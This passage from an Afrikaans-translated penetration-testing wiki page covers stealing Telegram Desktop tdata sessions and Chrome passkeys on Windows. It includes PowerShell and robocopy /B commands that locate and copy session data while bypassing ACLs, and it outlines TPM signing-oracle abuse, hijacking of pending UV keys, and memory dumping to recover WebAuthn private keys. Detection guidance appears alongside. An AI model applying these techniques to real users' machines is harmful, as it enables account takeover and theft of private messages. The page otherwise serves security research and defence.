base64 -d sqlstudio.b64 > sqlstudio.bin
```

## <span class="translation-source-anchor" id="browser-session-and-cookie-theft-via-chrome-devtools-protocol"></span>Diefstal van blaaiersessies en -koekies via die Chrome DevTools-protokol

{{#ref}}
../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md#enabling-cdp-inside-a-live-chromium-process
{{#endref}}

## <span class="translation-source-anchor" id="telegram-desktop-tdata-session-theft"></span>Diefstal van Telegram Desktop se `tdata`-sessie

Telegram Desktop hou magtigings- en rekeningtoestand in sy **`tdata`** -gids. ’n Gekopieerde sessie kan met versoenbare gereedskap gelaai word om te staaf sonder die rekeningwagwoord, solank die magtiging geldig bly; as plaaslike-data-enkripsie aangeskakel is, benodig die dief ook die wagwoordkode. ’n Geverifieerde sessie kan dan identiteitsdata, metadata oor gesprekke en lidmaatskap, boodskappe en aflaaibare media blootlê.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="discovery-and-acquisition"></span>Ontdekking en verkryging

Soek in beide geïnstalleerde en draagbare uitlegte; Microsoft Store-pakketname verskil, dus lys pakketgidse wat `TelegramMessenge` bevat en ondersoek hul `LocalCache\Roaming`-subboom.<sup>[[10]](#references)</sup>

```powershell
# Standard Telegram Desktop installation
$env:APPDATA + '\Telegram Desktop\tdata'

# Microsoft Store packages
Get-ChildItem "$env:LOCALAPPDATA\Packages" -Directory |
  Where-Object Name -Like '*TelegramMessenge*' |
  ForEach-Object { Get-ChildItem "$($_.FullName)\LocalCache\Roaming" -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue }

# Portable/nonstandard copies (expensive and noisy)
Get-ChildItem C:\ -Recurse -Directory -Filter tdata -ErrorAction SilentlyContinue
```

As gewone leesaksies misluk en die proses se token **reeds bevat en geaktiveer het** `SeBackupPrivilege`, bied rugsteunbewuste toegang ’n terugvalopsie; dit verkry nie die voorreg of verhoog die proses se regte nie. `CreateFileW` met `FILE_FLAG_BACKUP_SEMANTICS` kan rugsteun-/herstelsemantiek aanvra en lêersekuriteitskontroles omseil wanneer die vereiste tokenvoorregte teenwoordig is, maar die vlag alleen oorbrug nie ’n onversoenbare deel-sluiting nie.<sup>[[10]](#references)[[11]](#references)</sup>

Vir lêers wat tans gesluit is, skep/lees ’n **Volume Shadow Copy**; vir lêers wat deur ACL’s geblokkeer word, gebruik `robocopy /B` rugsteunmodus en omseil dit lêer- en gids-ACL’s.<sup>[[10]](#references)[[12]](#references)</sup>

```cmd
whoami /priv
robocopy "%APPDATA%\Telegram Desktop\tdata" "C:\Temp\tdata" /E /B
```

’n Inplanting wat bandwydte in ag neem, kan eers slegs die lêerpad-inventaris indien, ’n kiekie-identifiseerder plus die paaie wat reeds deur die C2 gestoor is ontvang, en slegs ontbrekende lêers oplaai. Klein, inkrementele oordragte ná rekursiewe `tdata`-enumerasie kan dus steeds op suksesvolle sessiediefstal dui.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-containment"></span>Opsporing en inperking

Korreleer rekursiewe toegang tot `tdata` deur ’n nie-Telegram-proses met die aktivering van `SeBackupPrivilege`, lêeropenings met rugsteunsemantiek, VSS-aktiwiteit of ’n kinderproses `robocopy.exe` wat `/B` gebruik. Soek ook na vinnige enumerasie van beide `%APPDATA%` en `%LOCALAPPDATA%\Packages`, gevolg deur uitgaande verbindings vanaf dieselfde proses. Nadat ’n stelsel gekompromitteer is, gebruik **Instellings → Toestelle** (of **Privaatheid en sekuriteit → Aktiewe sessies**) om onbekende sessies te beëindig; die aktivering van tweestap-verifikasie alleen herroep nie ’n magtiging wat reeds gesteel is nie.<sup>[[10]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="passkeys--webauthn-credential-theft-from-chrome-on-windows"></span>Diefstal van wagwoordsleutels / WebAuthn-bewyse uit Chrome op Windows

As kode-uitvoering verkry word as die **slagoffer-gebruiker** op ’n Windows-gasheer met **Chrome + Google Wagwoordbestuurder-gesinkroniseerde wagwoordsleutels**, word wagwoordsleutels ’n interessante teiken ná uitbuiting, selfs **sonder administrateur-/SYSTEM-regte**.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="interesting-local-artifacts"></span>Interessante plaaslike artefakte

```text
%LocalAppData%\Google\Chrome\User Data\<Profile>\Sync Data\LevelDB
%LocalAppData%\Google\Chrome\User Data\<Profile>\passkey_enclave_state
```

- **`Sync Data\LevelDB`** stoor protobuf-geënkodeerde **`WebauthnCredentialSpecifics`** -rekords. ’n Proses wat as dieselfde gebruiker loop, kan die **RP-ID**, **gebruikersnaam**, **bewys-ID** en geënkripteerde materiaal van die private sleutel vir gesinkroniseerde wagwoordsleutels lys.<sup>[[5]](#references)</sup>
- **`passkey_enclave_state`** stoor plaaslike toestelregistrasietoestand, soos **`wrapped_identity_private_key`** en die omhulde geheim wat gebruik word om gesinkroniseerde geloofsbriewe te herstel.<sup>[[4]](#references)</sup>

Vinnige triage:

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### <span class="translation-source-anchor" id="tpm-bound-key-blobs-can-still-be-abused-as-a-local-signing-oracle"></span>TPM-gebonde sleuteldatablokke kan steeds misbruik word as ’n plaaslike ondertekeningsorakel

As die blaaier ’n TPM-gesteunde identiteitsleutel uitvoer as **`NCRYPT_OPAQUE_KEY_BLOB`** en dié blok in gebruikertoeganklike toestand stoor, hoef wanware **nie** die rou private sleutel te onttrek nie. Dit kan die blok eenvoudig op dieselfde **masjien** herinvoer en die plaaslike TPM vra om data wat deur die aanvaller beheer word, te onderteken:<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Dit beteken dat **hardewarebinding uitvoer na ’n ander toestel voorkom, maar nie gebruik deur dieselfde gebruiker op die gekompromitteerde eindpunt nie**.

### <span class="translation-source-anchor" id="practical-abuse-paths"></span>Praktiese misbruikroetes

1. **Wagwoord-sleutel-/toestelidentiteit-aflos**<sup>[[4]](#references)</sup>
   - Tel `WebauthnCredentialSpecifics` uit Chrome se LevelDB op.
   - Begin ’n wagwoordsleutel-aanmelding en verkry ’n vars WebAuthn-uitdaging.
   - Gebruik die gesteelde `wrapped_identity_private_key`-blob op die slagoffer se TPM om die wolkverifikasieversoekbinding te onderteken.
   - Stuur die teruggekryde bewering aan die vertrouende party deur.
   - Dit is veral waardevol wanneer die RP `userVerification=preferred` aanvaar of versuim om bewerings met **`UV=0`** te verwerp.
2. **Kaping van hangende UV-sleutel**<sup>[[4]](#references)</sup>
   - Dwing herregistrasie af deur `passkey_enclave_state` uit te vee of deur ’n geldige ondertekende `device/forget`-bewerking te stuur.
   - As registrasie die toestel in **`uv_key_pending`** laat, registreer ’n aanvallerbeheerde UV-publieke sleutel.
   - As die verskaffer nie die attestasie-/veiligehardeware-oorsprong van die nuwe UV-sleutel verifieer nie, word latere handtekeninge van die aanvallersleutel as **`UV=1`** behandel.
3. **Diefstal van hoofgeheim-/SDS-herstel**<sup>[[4]](#references)</sup>
   - Dwing herstel of heraansluiting af sodat Chrome die hoofgeheim vir die gesinkroniseerde wagwoordsleutel ophaal.
   - Hou dop vir herskepping/wysiging van `passkey_enclave_state`, en stort dan Chrome se geheue af terwyl die gewone teks van die **sekuriteitsdomeingeheim (SDS)** daarin voorkom.
   - Gebruik die herwonne SDS om die geënkripteerde velde in elke `WebauthnCredentialSpecifics`-rekord te dekripteer en draagbare WebAuthn-private sleutels te herwin.

### <span class="translation-source-anchor" id="dfir--detection-ideas"></span>DFIR-/opsporingsidees

- Monitor **uitvee/her-skepping** van `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Stel ’n waarskuwing in vir abnormale toegang tot Chrome se **`Sync Data\LevelDB`** deur prosesse wat nie blaaiers is nie.
- Stel ’n waarskuwing in vir **Chrome-geheuestortings** of verdagte geheuetoegang tussen prosesse.
- Ondersoek herhaalde versoeke vir ’n **Google Wagwoordbestuurder-herstel-PIN** of onverwagte herregistrasie.
- Onthou dat WebAuthn se **`signCount`** dikwels nie nuttig is vir gesinkroniseerde wagwoordsleutels nie, omdat dit onveranderd kan bly; klassieke kloonopsporing is dus swak.
## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Unit 42 – ’n Ondersoek na jare se onopgemerkte operasies wat hoëwaardesektore geteiken het](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo: Word VBA-makro-uitvissing via SMTP → hMailServer-geloofsbriefdekripsie → Veeam CVE-2023-27532 na SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Binne Ink Dragon: Onthulling van die aflosnetwerk en innerlike werking van ’n geheimsinnige offensiewe operasie](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Slaag met die wagwoordsleutel: ’n Nuwe aanvalsvlak in wagwoordlose verifikasie](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – `NCryptCreatePersistedKey` / CNG-sleutelberging](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Windows-inbraak: Aanvalle op Microsoft-stelsels en -netwerke](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Hoe die Active Directory-databewaarplek werklik werk: binne NTDS.dit (Deel 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Lsass-wagwoorde op afstand uitdump](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho brei sy kuberspioenasie-arsenaal uit met die Still Toolkit](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – CreateFileW-funksie en `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Robocopy `/B`-rugsteunmodus](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [Telegram-gereelde vrae – beëindiging van aktiewe sessies](https://telegram.org/faq)
- [14] [Microsoft Learn: Afstandbewysingsbeskerming en Beperkte Administrasie](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn: Beskerming en bestuur van geloofsbriewe](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - ondersteunde insette en vinnige begin](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB: Kontrolepunt](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
- [19] [Eenheid 42 – QUIC en Covert: Nuwe HTTP/3-aangedrewe RAT’s teiken regerings in Suidoos-Asië](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
